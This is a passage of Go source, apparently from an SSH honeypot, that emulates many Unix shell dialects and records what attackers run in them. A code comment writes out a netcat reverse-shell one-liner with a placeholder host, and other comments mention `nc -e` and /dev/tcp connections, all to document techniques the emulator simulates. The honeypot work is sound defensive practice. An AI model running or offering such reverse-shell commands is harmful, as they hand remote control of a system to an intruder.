// Package shell interprets the command languages of the simulated systems.
package shell

import (
	"bufio"
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"log/slog"
	"maps"
	"net/netip"
	"path"
	"slices"
	"strconv"
	"strings"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/clock"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"golang.org/x/term"
	"mvdan.cc/sh/v3/syntax"
)

const (
	// maxSteps bounds the simple commands one call to Run may execute, so that
	// an endless loop ends.
	maxSteps = 10000

	// maxDepth bounds nested function, eval, source, and substitution recursion.
	maxDepth = 64

	// maxCaptureBytes bounds per-command captured output passed to OnCommand.
	maxCaptureBytes = 64 << 10

	// maxVarBytes caps a single shell variable's value size against exponential
	// expansion bombs (e.g. x=$x$x in a loop).
	maxVarBytes = 1 << 20
)

// Dialect selects shell-specific behavior such as echo flags, error wording,
// and builtins.
type Dialect int

const (
	// DialectBash matches GNU bash (Linux personas, Solaris root, Haiku).
	DialectBash Dialect = iota
	// DialectKsh matches SysV ksh93 (Solaris /usr/bin/sh, AIX /usr/bin/ksh).
	DialectKsh
	// DialectV7 is the Seventh Edition's Bourne shell as 4.3BSD shipped it
	// (NeXTSTEP and ULTRIX /bin/sh).
	DialectV7
	// DialectSVR4 is System V's Bourne shell (UnixWare sh, ULTRIX sh5).
	DialectSVR4
	// DialectPOSIX matches BSD /bin/sh and OpenBSD pdksh (FreeBSD, OpenBSD, NetBSD, ULTRIX).
	DialectPOSIX
	// DialectBusyBox matches BusyBox ash (OpenWrt, embedded Linux routers).
	DialectBusyBox
	// DialectDash matches the Debian Almquist shell, /bin/sh on Debian and
	// Ubuntu, which numbers its error messages by input line.
	DialectDash
	// DialectAsh matches the BSDs' Almquist shells, /bin/sh on NetBSD, FreeBSD and
	// DragonFly, whose builtins report errors without the shell's name.
	DialectAsh
	// DialectCsh matches tcsh, /bin/csh on FreeBSD and DragonFly.
	DialectCsh
)

// A Command is a program. It returns the exit status.
type Command func(ctx context.Context, p *Proc) int

// Proc is one running program.
type Proc struct {
	Sh     *Shell
	Env    map[string]string
	Stdin  io.Reader
	Stdout io.Writer
	Stderr io.Writer
	Path   string   // the program file, with symbolic links resolved
	Args   []string // Args[0] is the name the program was invoked by
	PID    int
	// NativeFallback is set by a native command when it reaches a modeling limit.
	NativeFallback *NativeFallback

	command bool // run by way of command, which makes no builtin special
}

// NativeFallback carries optional source that the native command already
// obtained through its normal input path.
type NativeFallback struct {
	Source string
}

// Abs returns name relative to the working directory.
func (p *Proc) Abs(name string) string {
	return p.Sh.abs(name)
}

// Printf writes to standard output.
func (p *Proc) Printf(format string, args ...any) {
	printf(p.Stdout, format, args...)
}

// Errorf writes a line to standard error.
func (p *Proc) Errorf(format string, args ...any) {
	printf(p.Stderr, format+"\n", args...)
}

// ShellErrorf reports an error from the shell running p, such as that it
// cannot execute p's program, prefixed as the shell prefixes its errors.
func (p *Proc) ShellErrorf(format string, args ...any) {
	p.Sh.errorf(p.Stderr, format, args...)
}

// Terminal reports whether standard output is the user's terminal.
func (p *Proc) Terminal() bool {
	return p.Sh.TTY != nil && p.Stdout == p.Sh.Stdout
}

// StdoutIsTerminal reports whether stdout leads to a terminal, even in a
// non-interactive child shell that inherited its parent's output.
func (p *Proc) StdoutIsTerminal() bool {
	_, terminal := p.Stdout.(*TerminalWriter)
	return terminal || p.Terminal()
}

// StderrIsTerminal is StdoutIsTerminal for standard error.
func (p *Proc) StderrIsTerminal() bool {
	_, terminal := p.Stderr.(*TerminalWriter)
	return terminal || p.Sh.TTY != nil && p.Stderr == p.Sh.Stderr
}

// StdinIsTerminal reports whether standard input comes from a terminal, even
// one a background job would be stopped for reading.
func (p *Proc) StdinIsTerminal() bool {
	switch p.Stdin.(type) {
	case *TerminalReader, *ttyStdinReader:
		return true
	default:
		return p.Sh.TTY != nil && p.Stdin == p.Sh.Stdin
	}
}

// TerminalReader marks an input stream as terminal-backed.
type TerminalReader struct{ io.Reader }

// TerminalWriter marks an output stream as terminal-backed across redirections
// and child shells.
type TerminalWriter struct{ io.Writer }

// ExecReplaced reports whether a non-interactive shell (-c) exec-optimized
// itself away to run this single simple command directly, as bash does for
// `ssh host 'LC_ALL=C top -bn1'`.
func (p *Proc) ExecReplaced() bool {
	return p.Sh != nil && p.Sh.execReplaced && p.Sh.depth == 0
}

// CommandString returns the raw command string passed to RunCommand, or "" for
// interactive sessions.
func (p *Proc) CommandString() string {
	if p.Sh == nil {
		return ""
	}
	return p.Sh.cmdLine
}

// Subshell returns a new shell process started by the program, reading
// stdin and writing stdout and stderr, as nc -e starts one. Commands run
// in it keep their state, such as the directory, between calls.
func (p *Proc) Subshell(stdin io.Reader, stdout, stderr io.Writer) *Shell {
	c := p.Sh.sub(true)
	c.Stdin, c.Stdout, c.Stderr = stdin, stdout, stderr
	c.interactive = false
	return c
}

// StdoutFIFO reports whether the program writes into a named pipe, as nc
// does in the reverse shell `cat /tmp/f | sh -i 2>&1 | nc HOST PORT >/tmp/f`.
func (p *Proc) StdoutFIFO() bool {
	w, ok := p.Stdout.(*fileWriter)
	if !ok {
		return false
	}
	n, err := p.Sh.FS.Stat(w.path)
	return err == nil && n.Mode&fs.ModeNamedPipe != 0
}

// StdoutClosed reports whether standard output is a pipe that nobody reads any
// more, so that writing to it ends the program.
func (p *Proc) StdoutClosed() bool {
	b, ok := p.Stdout.(*limitedBuffer)
	return ok && b.closed()
}

// Netcat runs the shell's Netcat hook, which simulates nc, tftp, and
// BusyBox's ftpget, reporting false when there is none
// or it does not simulate this command line.
func (p *Proc) Netcat(ctx context.Context) (int, bool) {
	if p.Sh.Netcat == nil {
		return 0, false
	}
	return p.Sh.Netcat(ctx, p)
}

// Delegate hands an explicitly unsupported native invocation to Unknown.
func (p *Proc) Delegate(ctx context.Context) int {
	return p.DelegateSource(ctx, "")
}

// DelegateSource also supplies source already read by the native command,
// such as a script from the virtual filesystem.
func (p *Proc) DelegateSource(ctx context.Context, source string) int {
	if p.Sh == nil {
		return 126
	}
	request := *p
	request.NativeFallback = &NativeFallback{Source: source}
	return p.Sh.delegateUnknown(ctx, &request)
}

// printf writes to w. A write that fails, to a terminal or a pipe, is not
// something a shell reports.
func printf(w io.Writer, format string, args ...any) {
	fmt.Fprintf(w, format, args...) //nolint:errcheck // see above
}

// TTY is the user's interactive terminal. *golang.org/x/term.Terminal
// satisfies this interface directly.
type TTY interface {
	ReadLine() (string, error)
	ReadPassword(prompt string) (string, error)
	SetPrompt(prompt string)
}

// Job is a program started in the background.
type Job struct {
	Start  time.Time
	End    time.Time // zero if it has no known end
	Cmd    string
	text   string // Cmd as the shell shows it
	PID    int
	id     int    // what %1 and so on refer to
	Status int    // once it has ended
	holds  bool   // whether it has the shell's output open
	signal string // what ended it, if a signal
	fresh  bool   // whether it was killed since the last prompt
	quick  bool   // whether it is over by the next prompt
}

// procs is shared by a shell and every shell it starts.
type procs struct {
	jobs      []Job
	late      []late // what background jobs have yet to print
	lateBytes int
	first     *Shell // the one that started the others
	rested    int    // steps that sleeping has made up for
	next      int
	ended     map[int]int // the status of shells that a subshell has killed
}

type savedVar struct {
	val      string
	existed  bool
	exported bool
	arr      *array
	attrs    string
}

// Shell is one shell process and the state it gives the programs it runs.
type Shell struct {
	FS        *vfs.FS
	Stdin     io.Reader
	Stdout    io.Writer
	Stderr    io.Writer
	TTY       TTY       // nil unless the shell is interactive
	Login     time.Time // when the session began, as utmp records the login
	Line      string    // the terminal as utmp names it; "" means "pts/0"
	ttyOut    io.Writer // unwrapped terminal stdout saved by RunInteractive
	ttyErr    io.Writer // unwrapped terminal stderr saved by RunInteractive
	capOut    io.Writer // per-command transcript capture buffer saved by RunInteractive
	rawMux    *RawMux   // single-reader raw/cooked TTY multiplexer for interactive sessions
	win       *winSize  // thread-safe terminal dimensions shared across subshells
	Cmds      map[string]Command
	Unknown   Command // runs programs with no native implementation
	ExecDelay func(ctx context.Context, resolvedPath string)
	// ObserveExec receives virtual program executions after they return. It
	// also sees programs started in child shells that inherit the callback.
	ObserveExec   func(proc *Proc, started time.Time, status int)
	OnUnsupported func(kind, detail string)
	// Netcat, if set, simulates an nc command line, reporting false for
	// one it leaves to the program's own handler.
	Netcat func(ctx context.Context, p *Proc) (int, bool)
	// OpenTCP, if set, connects a bash /dev/tcp/HOST/PORT redirection,
	// reporting why it failed in strerror(3) wording.
	OpenTCP func(ctx context.Context, fsys *vfs.FS, host, port string) (io.ReadWriteCloser, error)
	// Resolve, if set, looks name up in DNS for programs such as getent
	// and ping, returning no addresses for a name that does not resolve.
	Resolve        func(ctx context.Context, name string) []netip.Addr
	moved          []movedFDs          // standard streams exec redirected, in order
	descs          map[int]*descriptor // descriptors above 2 that exec opened, closed when the command line ends
	OnCommandStart func(cmd string)
	OnCommand      func(cmd, output string, exitCode int)
	Bash           BashInfo            // the GNU bash build; a known version also enables prompt escape decoding
	promptFn       func(*Shell) string // prompt function saved by RunInteractive for nested bash
	interrupt      context.CancelFunc  // ends the command line an interactive shell is running
	client         io.Writer           // where the output of a recorded command goes
	flushCommand   func()              // flushes parent OnCommand before entering a nested interactive shell
	Vars           map[string]string
	arrays         map[string]*array
	attrs          map[string]string // what declare made of variables, as letters
	exportedFuncs  map[string]bool
	shopts         map[string]bool // shopt options changed from their defaults
	dirStack       []string        // what pushd keeps, without the current directory
	pipes          []pipe          // process substitutions of the commands running
	pipeStatus     []int           // the statuses of the last pipeline
	calls          []string        // the functions running, the first one first
	subshells      int             // how many shells this one is a part of
	sourceFile     string          // the file being read with .
	text           string          // the source being run
	Export         map[string]bool
	Aliases        map[string]string // if non-nil, the shell has alias and unalias
	readonly       map[string]bool   // variables that may not be assigned or unset
	opts           map[string]bool   // set -o options changed from their defaults
	funcs          map[string]*syntax.Stmt
	procs          *procs
	Dir            string
	localScopes    []map[string]savedVar
	Params         []string // $0 and the positional parameters
	aliasing       []string // aliases being expanded
	History        []string
	initialEnviron string        // the shell's environment at process creation
	historyNew     int           // history lines added since the history file was last read or written
	LoginUser      string        // who logged in, as utmp records it; su does not change it
	owner          string        // the process's user if not FS.User, as for set-user-ID programs
	ancestors      []VirtualProc // the processes above this one, the login shell first
	PathExt        []string      // suffixes tried after a program's bare name, as OS/2 kLIBC finds ls.exe for ls
	Dialect        Dialect
	Status         int
	substStatus    int // last command substitution in the current statement, or zero
	PID            int
	LastBG         int
	Umask          int
	Cols           int // terminal width in columns (0 defaults to 80)
	Rows           int // terminal height in rows (0 defaults to 24)

	// BusyBox is the version of the BusyBox whose ash this is, such as
	// "1.20.2", if known; its wording changed over the years.
	BusyBox string

	zos        bool            // z/OS UNIX /bin/sh, whose messages carry their FSUM and EDC IDs
	korn       bool            // a Korn shell, with whence and the history alias
	pdksh      bool            // OpenBSD's ksh, also its sh: the public domain Korn shell
	netbsd     bool            // NetBSD's sh, and not FreeBSD's
	ksh93      bool            // the Korn shell of 1993, as Solaris has it, and not AIX's older one
	edits      []edit          // what the last check would change in the source
	frames     []frame         // for ksh93's messages
	scoped     map[string]bool // ksh93 functions with variables of their own
	shellName  string          // $0, while a function of ksh93's has another
	traceLater []string        // redirections to trace after the command
	uxLabels   bool            // UnixWare, whose sh labels its messages UX:sh
	bsd44      bool            // 4.4BSD ash (Rhapsody /bin/sh), whose find_command/exverror omit the shell name

	// The Bourne shells' own state.
	hashed         map[string]int    // how often a command found on PATH has run
	ulimits        map[string]string // limits set, by letter, the hard ones after an H
	optind, optoff int               // where getopts is: the argument, and the letter in it
	prompted       bool              // -i was given, so errors leave the shell running
	aborted        bool              // an error has taken the shell back to its prompt

	traps      map[string]string // what trap runs on a signal or, for EXIT, at the end
	inherited  map[string]string // the traps of the shell this one was forked from
	unchecked  int               // conditions being evaluated, whose failures set -e ignores
	traceDepth int               // command substitutions and evals under way, which set -x shows
	loops      int               // loops being run

	badSyntax    bool   // whether the source last run failed to parse
	commandName  string // eval, exec or a file read with ., which some shells name in errors
	sourced      int    // how many files read with . are running
	forked       bool   // a part of a shell, such as ( )
	forkPID      int    // its own process ID, once anyone has asked
	viaCommand   bool   // a builtin runs by way of command, which makes none special
	substituting bool   // the commands come from backquotes
	evaluating   bool   // the commands being read are those given to eval
	fromStdin    bool   // whether the commands come from standard input

	lineBase int               // input lines read before the source now running
	live     map[string]string // the aliases there were when the shell read the line
	funcLine int               // the line the function running starts on
	lineno   int               // line of the running command, for error messages
	steps    int
	depth    int
	brk      int // enclosing loops still to break out of
	cont     int // enclosing loops still to continue

	interactive  bool   // reading commands from a terminal, so bash omits line numbers
	cmdString    bool   // running a -c command string
	script       bool   // running a script file, which $0 names
	cmdLine      string // raw command string passed to RunCommand
	execReplaced bool   // single simple command under -c; bash exec-replaces itself
	atPrompt     bool   // the interactive shell itself, not a subshell of it
	Exited       bool
	ret          bool
}

// New returns a bash shell with process ID pid, running in dir with env, which
// is exported.
func New(fsys *vfs.FS, pid int, dir string, env map[string]string) *Shell {
	return NewWithShell(fsys, pid, dir, env, env["SHELL"])
}

// NewWithShell selects the interpreter independently of its inherited environment.
func NewWithShell(fsys *vfs.FS, pid int, dir string, env map[string]string, shPath string) *Shell {
	vars := maps.Clone(env)
	if vars == nil {
		vars = make(map[string]string)
	}
	shellName := "bash"
	dialect := DialectBash
	if shPath != "" {
		base := path.Base(shPath)
		if base == "nologin" || base == "false" || base == "true" || base == "sync" {
			// System accounts (e.g. daemon, www, nobody) have /usr/sbin/nologin
			// or /bin/false in /etc/passwd; never leak "nologin:" as $0.
			switch {
			case hasBusyBox(fsys):
				shellName = "sh"
				dialect = DialectBusyBox
			case fsys != nil && !hasBash(fsys):
				shellName = "sh"
				dialect = DialectPOSIX
			default:
			}
		} else if base != "" && base != "." && base != "/" {
			shellName = base
			bourne, isBourne := bourneDialect(fsys, shPath)
			switch {
			case isBourne:
				dialect = bourne
			case base == "bash":
				dialect = DialectBash
			case base == "csh" || base == "tcsh":
				dialect = DialectCsh
			case base == "ash" || hasBusyBox(fsys):
				dialect = DialectBusyBox
			case base == "dash" || base == "sh" && hasDash(fsys):
				dialect = DialectDash
			case base == "sh" && hasFile(fsys, "/etc/config/netif.options"): // IRIX, whose sh is ksh
				dialect = DialectKsh
			case base == "sh" && (freeBSDFamily(fsys) || hasFile(fsys, "/netbsd")):
				dialect = DialectAsh
			case strings.HasPrefix(shPath, "/usr/bin/") && (base == "sh" || strings.HasPrefix(base, "ksh")):
				dialect = DialectKsh
			default:
				dialect = DialectPOSIX
			}
		}
	}
	loginUser := ""
	if fsys != nil {
		loginUser = fsys.User
	}
	if _, set := vars["PATH"]; !set && (dialect == DialectBash || dialect == DialectDash) {
		vars["PATH"] = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin" // built into it
	}
	s := &Shell{
		FS:             fsys,
		Dir:            dir,
		Vars:           vars,
		arrays:         make(map[string]*array),
		Aliases:        make(map[string]string), // every Bourne and C shell has alias
		Export:         make(map[string]bool),
		funcs:          make(map[string]*syntax.Stmt),
		procs:          &procs{next: pid + 1},
		win:            &winSize{},
		Params:         []string{shellName},
		Dialect:        dialect,
		PID:            pid,
		Umask:          0o022,
		Login:          time.Now().UTC(),
		LoginUser:      loginUser,
		initialEnviron: procEnviron(env),

		hashed: make(map[string]int),
	}
	s.procs.first = s
	s.identify()
	for k := range env {
		s.Export[k] = true
	}
	if s.Vars["IFS"] == "" {
		s.Vars["IFS"] = " \t\n"
	}
	if s.bourne() {
		s.Aliases = nil // which came with later shells, as did PWD
		delete(s.Vars, "PWD")
		delete(s.Export, "PWD")
		s.bourneDefaults()
	} else if s.Vars["PWD"] == "" {
		s.Vars["PWD"], s.Export["PWD"] = dir, true
	}
	if s.Vars["SHLVL"] == "" {
		s.deepen()
	}
	return s
}

// identify works out from the system which shell of its dialect s is.
func (s *Shell) identify() {
	posix := s.Dialect == DialectPOSIX
	// Only a z/OS UNIX file system has the TSO bridge /bin/tsocmd, only
	// OpenBSD has rcctl, only UnixWare has a cf.d kernel build tree, and
	// Rhapsody has /mach_kernel.
	s.zos = posix && hasFile(s.FS, "/bin/tsocmd")
	s.pdksh = posix && (hasFile(s.FS, "/usr/sbin/rcctl") || hasFile(s.FS, "/netbsd")) // the ksh of OpenBSD and NetBSD
	s.uxLabels = s.Dialect == DialectSVR4 && hasFile(s.FS, "/etc/conf/cf.d")
	s.bsd44 = posix && hasFile(s.FS, "/mach_kernel")
	s.netbsd = s.Dialect == DialectAsh && hasFile(s.FS, "/netbsd")
	s.ksh93 = s.Dialect == DialectKsh && !hasKsh88(s.FS)
	// UNICOS /bin/sh is the Korn shell (SR-2011: "sh (see ksh)").
	if s.ksh93 {
		s.identifyAliases()
	}
	s.korn = s.Dialect == DialectKsh || s.zos || posix && hasFile(s.FS, "/etc/udb")
}

// hasKsh88 reports whether fsys holds a system whose ksh is that of 1988:
// AIX, IBM i, IRIX, or UnixWare.
func hasKsh88(fsys *vfs.FS) bool {
	return slices.ContainsFunc([]string{"/usr/bin/lslpp", "/QOpenSys", "/etc/config/netif.options", "/etc/conf/cf.d"},
		func(name string) bool { return hasFile(fsys, name) })
}

// deepen counts s in SHLVL, as bash, ksh93 and tcsh do.
func (s *Shell) deepen() {
	if s.Dialect == DialectBash || s.ksh93 || s.Dialect == DialectCsh && hasFile(s.FS, "/bin/tcsh") {
		n, _ := strconv.Atoi(s.Vars["SHLVL"]) //nolint:errcheck // 0 if it is no number
		s.Vars["SHLVL"], s.Export["SHLVL"] = strconv.Itoa(max(n, 0)+1), true
	}
}

// SetLoginShell marks s as a login shell (argv[0] prefixed with "-", matching
// login(1) and sshd), so that $0 and the error messages of the shells that
// start with it say "-bash" or "-sh".
func (s *Shell) SetLoginShell() {
	named := s.pdksh || slices.Contains([]Dialect{DialectBash, DialectBusyBox, DialectAsh, DialectDash}, s.Dialect)
	if named && len(s.Params) > 0 && s.Params[0] != "" && !strings.HasPrefix(s.Params[0], "-") {
		s.Params[0] = "-" + s.Params[0]
	}
}

// Jobs returns the programs started in the background that have neither ended
// nor been killed.
func (s *Shell) Jobs() []Job {
	return slices.DeleteFunc(slices.Clone(s.procs.jobs), Job.ended)
}

// Kill ends the background job pid, reporting whether there was one.
func (s *Shell) Kill(pid int) bool { return s.kill(pid, "TERM") }

// forget drops the job pid, which failed to start.
func (s *Shell) forget(pid int) {
	s.procs.jobs = slices.DeleteFunc(s.procs.jobs, func(j Job) bool { return j.PID == pid })
}

// unsupported records a parsed construct that the evaluator does not handle,
// so real-world attacker usage gaps can be ranked.
func (s *Shell) unsupported(kind, detail string) {
	if s.OnUnsupported != nil {
		s.OnUnsupported(kind, detail)
		return
	}
	slog.Info("unsupported shell construct", "kind", kind, "detail", detail)
}

// abs returns name relative to the working directory.
func (s *Shell) abs(name string) string {
	if path.IsAbs(name) {
		return path.Clean(name)
	}
	return path.Join(s.Dir, name)
}

// fork returns a new process ID.
func (s *Shell) fork() int {
	s.procs.next++
	return s.procs.next - 1
}

// LastPID returns the last process ID s or any shell it started has used.
func (s *Shell) LastPID() int { return s.procs.next - 1 }

// sub returns a child shell. A subshell keeps everything; a new shell
// process keeps only exported variables.
func (s *Shell) sub(process bool) *Shell {
	c := *s
	c.Vars = maps.Clone(s.Vars)
	c.arrays = make(map[string]*array, len(s.arrays))
	for k, v := range s.arrays {
		c.arrays[k] = v.clone()
	}
	c.attrs, c.shopts, c.exportedFuncs = maps.Clone(s.attrs), maps.Clone(s.shopts), maps.Clone(s.exportedFuncs)
	c.dirStack, c.calls, c.pipes, c.pipeStatus = slices.Clone(s.dirStack), slices.Clone(s.calls), nil, nil
	c.subshells++
	c.Export = maps.Clone(s.Export)
	c.funcs = maps.Clone(s.funcs)
	c.readonly = maps.Clone(s.readonly)
	c.opts = maps.Clone(s.opts)
	c.Params = slices.Clone(s.Params)
	c.descs = maps.Clone(s.descs)
	c.moved = slices.Clip(s.moved)
	c.localScopes = slices.Clone(s.localScopes)
	for i := range c.localScopes {
		c.localScopes[i] = maps.Clone(c.localScopes[i])
	}
	c.hashed = maps.Clone(s.hashed)
	c.ulimits = maps.Clone(s.ulimits)
	// A new process starts with no traps, though it still ignores what its
	// parent did, and bash and ksh list the parent's until it has its own.
	c.traps, c.inherited = nil, nil
	if s.Dialect == DialectBash && s.Bash.atLeast(4, 0) || s.Dialect == DialectKsh {
		c.inherited = s.traps
	}
	for sig, cmd := range s.traps {
		if cmd == "" && sig != "EXIT" {
			c.setTrap(sig, "", false)
		}
	}
	if s.Dialect == DialectBash {
		c.loops = 0
	}
	c.forked, c.forkPID, c.traceLater = true, 0, nil
	c.steps, c.brk, c.cont, c.ret, c.Exited, c.aborted = 0, 0, 0, false, false, false
	c.flushCommand = nil
	c.atPrompt, c.prompted = false, false
	if process {
		if c.Aliases != nil {
			c.Aliases = make(map[string]string)
		}
		c.frames, c.scoped, c.shellName = nil, nil, ""
		maps.DeleteFunc(c.Vars, func(k, _ string) bool { return !s.Export[k] && k != "IFS" })
		clear(c.arrays)
		maps.DeleteFunc(c.funcs, func(name string, _ *syntax.Stmt) bool { return !c.exportedFuncs[name] })
		c.attrs, c.shopts, c.dirStack, c.calls, c.subshells = nil, nil, nil, nil, 0
		c.forked, c.sourced, c.sourceFile, c.commandName, c.evaluating, c.viaCommand = false, 0, "", "", false, false
		c.moved, c.opts, c.localScopes, c.inherited = nil, nil, nil, nil
		c.loops, c.unchecked, c.traceDepth = 0, 0, 0
		c.TTY = nil
		c.PID = s.fork()
	}
	return &c
}

// env returns the exported variables.
func (s *Shell) env() map[string]string {
	env := make(map[string]string)
	for k := range s.Export {
		if v, ok := s.Vars[k]; ok {
			env[k] = v
		}
	}
	return env
}

// name is what the shell calls itself in messages: $0, or for bash and the
// dash-like ones the file it is reading with a dot.
func (s *Shell) name() string {
	if s.Dialect == DialectBash && s.sourceFile != "" {
		return s.sourceFile
	}
	return s.Params[0]
}

// prefix starts an error message from the shell or, if builtin is set, from
// one of its builtins. Non-interactive bash numbers both by line, but before
// 5.1 a -c string starts at line 0, which only builtin errors still print.
func (s *Shell) prefix(builtin bool) string {
	switch {
	case s.uxLabels && s.interactive:
		return "UX:sh: ERROR: "
	case s.uxLabels:
		return "UX:sh (" + s.Params[0] + "): ERROR: "
	case s.bourne() && s.interactive:
		return ""
	case s.ksh93:
		if !builtin && s.commandName == "exec" {
			return s.ksh93Prefix(false) + "exec: "
		}
		return s.ksh93Prefix(builtin)
	case s.Dialect == DialectKsh && s.TTY != nil:
		return ""
	case s.Dialect == DialectDash:
		p := s.Params[0] + ": " + strconv.Itoa(max(s.lineno, 1)) + ": "
		if !builtin && s.commandName != "" {
			p += s.commandName + ": "
		}
		return p
	case s.Dialect == DialectAsh && !builtin && s.commandName != "":
		return s.commandName + ": "
	case (s.Dialect == DialectKsh || s.Dialect == DialectBash) && !builtin && s.commandName == "exec" && s.TTY == nil:
		command := s.commandName
		s.commandName = ""
		defer func() { s.commandName = command }()
		return s.prefix(false) + command + ": "
	case s.Dialect == DialectAsh && builtin, s.Dialect == DialectCsh, s.bsd44:
		return ""
	case s.Dialect == DialectBash && !s.interactive && (s.lineno > 0 || builtin && s.lineno == 0):
		return s.name() + ": line " + strconv.Itoa(s.lineno) + ": "
	case s.Dialect == DialectBusyBox:
		if builtin {
			return s.ashPrefix("")
		}
		return s.ashPrefix(s.commandName)
	case s.pdksh:
		return s.kshPrefix()
	default:
		return s.Params[0] + ": "
	}
}

// ashPrefix starts a BusyBox ash error as ash_vmsg does: with $0, then the
// command running, a builtin or the script, unless that is $0, then, when
// the shell is not interactive, the line. Reading stdin or a -c string, ash
// runs no command of its own, so its errors there carry no line.
func (s *Shell) ashPrefix(command string) string {
	p := s.Params[0] + ": "
	if command == "" && s.script {
		command = s.Params[0]
	}
	if command == "" {
		if s.BusyBox != "" && s.cmdString && !s.busyBoxBefore(1, 38) { // whose -c string does, from line 0
			p += "line " + strconv.Itoa(max(s.lineno-1, 0)) + ": "
		}
		return p
	}
	if command != s.Params[0] {
		p += command + ": "
	}
	if !s.interactive {
		p += "line " + strconv.Itoa(max(s.lineno, 1)) + ": "
	}
	return p
}

// busyBoxBefore reports whether this is the ash of a BusyBox older than
// major.minor. An unknown BusyBox is taken to be current.
func (s *Shell) busyBoxBefore(major, minor int) bool {
	maj, rest, _ := strings.Cut(s.BusyBox, ".")
	mnr, _, _ := strings.Cut(rest, ".")
	x, err1 := strconv.Atoi(maj)
	y, err2 := strconv.Atoi(mnr)
	return err1 == nil && err2 == nil && (x < major || x == major && y < minor)
}

// kshPrefix starts a pdksh error as error_prefix does: with the shell's name
// and, for input read from a file, its name and line. A script's name is the
// shell's own, so it is given once (/tmp/x[3]: ); stdin is <stdin>, unless
// it is a terminal; a -c string has no name.
func (s *Shell) kshPrefix() string {
	line := "[" + strconv.Itoa(max(s.lineno, 1)) + "]: "
	switch {
	case s.script:
		return s.Params[0] + line
	case s.interactive || s.cmdString || s.TTY != nil:
		return strings.TrimPrefix(s.Params[0], "-") + ": "
	default:
		return strings.TrimPrefix(s.Params[0], "-") + ": <stdin>" + line
	}
}

// errorf reports a shell error.
func (s *Shell) errorf(w io.Writer, format string, args ...any) {
	printf(w, s.prefix(false)+format+"\n", args...)
}

// Incomplete reports whether src ends partway through a command, so that a
// caller reading lines should read another before calling Run.
func (s *Shell) Incomplete(src string) bool {
	if s.bourne() {
		return s.bourneIncomplete(src)
	}
	if s.almquist() {
		if e, _ := s.check(src); e != nil {
			return e.eof()
		}
	}
	f, err := s.parse(src)
	if err != nil {
		return syntax.IsIncomplete(err)
	}
	open := false // a here-document still waiting for its delimiter
	syntax.Walk(f, func(n syntax.Node) bool {
		if r, ok := n.(*syntax.Redirect); ok && (r.Op == syntax.Hdoc || r.Op == syntax.DashHdoc) {
			open = open || !r.ClosePos.IsValid()
		}
		return !open
	})
	return open
}

// Run parses and runs src.
func (s *Shell) Run(ctx context.Context, src string) {
	s.steps, s.aborted = 0, false
	s.eval(ctx, src, fds{in: s.Stdin, out: s.Stdout, err: s.Stderr})
	s.closeSockets(nil)
}

// closeSockets closes the descriptors exec opened, except those the parent
// shell, whose own they are, passed down in inherited.
func (s *Shell) closeSockets(inherited map[int]*descriptor) {
	for fd, d := range s.descs {
		if inherited[fd] != d && d != nil && d.sock != nil {
			_ = d.sock.Close() //nolint:errcheck // nothing to report on a simulated socket
		}
	}
	s.descs = nil
}

// RunStream runs the commands read from r as they arrive, one complete
// command at a time, as a shell reading a pipe or socket does: a server
// driving a reverse shell sees each command's output before it sends the
// next. With prompt set, the shell is interactive and prompts on stderr.
func (s *Shell) RunStream(ctx context.Context, r io.Reader, prompt func(*Shell) string) int {
	return s.runStream(ctx, r, prompt, false)
}

// RunLogin runs a login shell without a terminal, as sshd starts for a client
// that asks for a shell but no pty: nothing prompts, echoes or announces
// jobs. Each command goes to OnCommand like those of RunInteractive.
func (s *Shell) RunLogin(ctx context.Context, r io.Reader) int {
	s.TTY = nil
	s.interactive, s.atPrompt = false, false
	if s.Dialect == DialectBash {
		delete(s.Vars, "PS1") // which only an interactive one has
	}
	return s.runStream(ctx, r, nil, true)
}

// A scriptInput is the input of a shell that reads its commands from a pipe
// or socket, which the commands it runs share with it.
type scriptInput struct {
	*bufio.Reader

	from io.Reader // what it reads
}

// A sharedInput is the input that a shell reading in blocks leaves for its
// commands: what it has not read itself.
type sharedInput struct{ io.Reader }

// isScriptInput reports whether r is the input of a shell that reads commands
// as they arrive, so that one started from it has to do the same.
func isScriptInput(r io.Reader) bool {
	switch r.(type) {
	case *scriptInput, sharedInput:
		return true
	default:
		return false
	}
}

func (s *Shell) runStream(ctx context.Context, r io.Reader, prompt func(*Shell) string, record bool) int {
	in, ok := r.(*scriptInput)
	if !ok {
		in = &scriptInput{Reader: bufio.NewReaderSize(r, 64<<10), from: r}
	}
	var stdin io.Reader = strings.NewReader("")
	if record {
		// Bash and ksh read a byte at a time, so that a command finds what
		// follows its own line. The others have read on.
		stdin = in
		if s.almquist() {
			stdin = sharedInput{in.from}
		}
	}
	s.fromStdin = true
	var pending strings.Builder
	lines := 0
	for !s.Exited && ctx.Err() == nil {
		if prompt != nil && pending.Len() == 0 {
			printf(s.Stderr, "%s", s.expandPrompt(prompt(s)))
		}
		line, err := in.ReadString('\n')
		pending.WriteString(line)
		if err == nil && s.Incomplete(pending.String()) {
			continue
		}
		src := pending.String()
		pending.Reset()
		if cmd := strings.TrimSpace(src); cmd != "" {
			s.lineBase = lines
			run := func() {
				s.steps, s.badSyntax, s.aborted = 0, false, false
				s.eval(ctx, src, fds{in: stdin, out: s.Stdout, err: s.Stderr})
			}
			if record {
				if s.OnCommandStart != nil {
					s.OnCommandStart(cmd)
				}
				s.Stdin = stdin
				s.recorded(cmd, run)
			} else {
				run()
			}
			if prompt == nil && s.badSyntax {
				break // which ends a shell that nobody types at
			}
		}
		lines += strings.Count(src, "\n")
		if err != nil {
			if prompt != nil && s.Dialect == DialectBash {
				printf(s.Stderr, "exit\n")
			}
			break
		}
	}
	s.end(ctx, fds{in: stdin, out: s.Stdout, err: s.Stderr})
	if record {
		s.linger(ctx)
	}
	return s.Status
}

// A transcript keeps the first max bytes written to it. Unlike a
// limitedBuffer it takes the rest without complaint, so that a command does
// not notice.
type transcript struct {
	bytes.Buffer

	max int
}

func (t *transcript) Write(p []byte) (int, error) {
	t.Buffer.Write(p[:min(len(p), t.max-t.Len())])
	return len(p), nil
}

// recorded calls run, which runs the command line cmd, and passes OnCommand
// what it printed. That is kept even if nobody is left to read it.
func (s *Shell) recorded(cmd string, run func()) {
	if s.OnCommand == nil {
		run()
		return
	}
	origOut, origErr := s.Stdout, s.Stderr
	s.client = origOut
	capBuf := transcript{max: maxCaptureBytes}
	flushed := false
	s.capOut = &capBuf
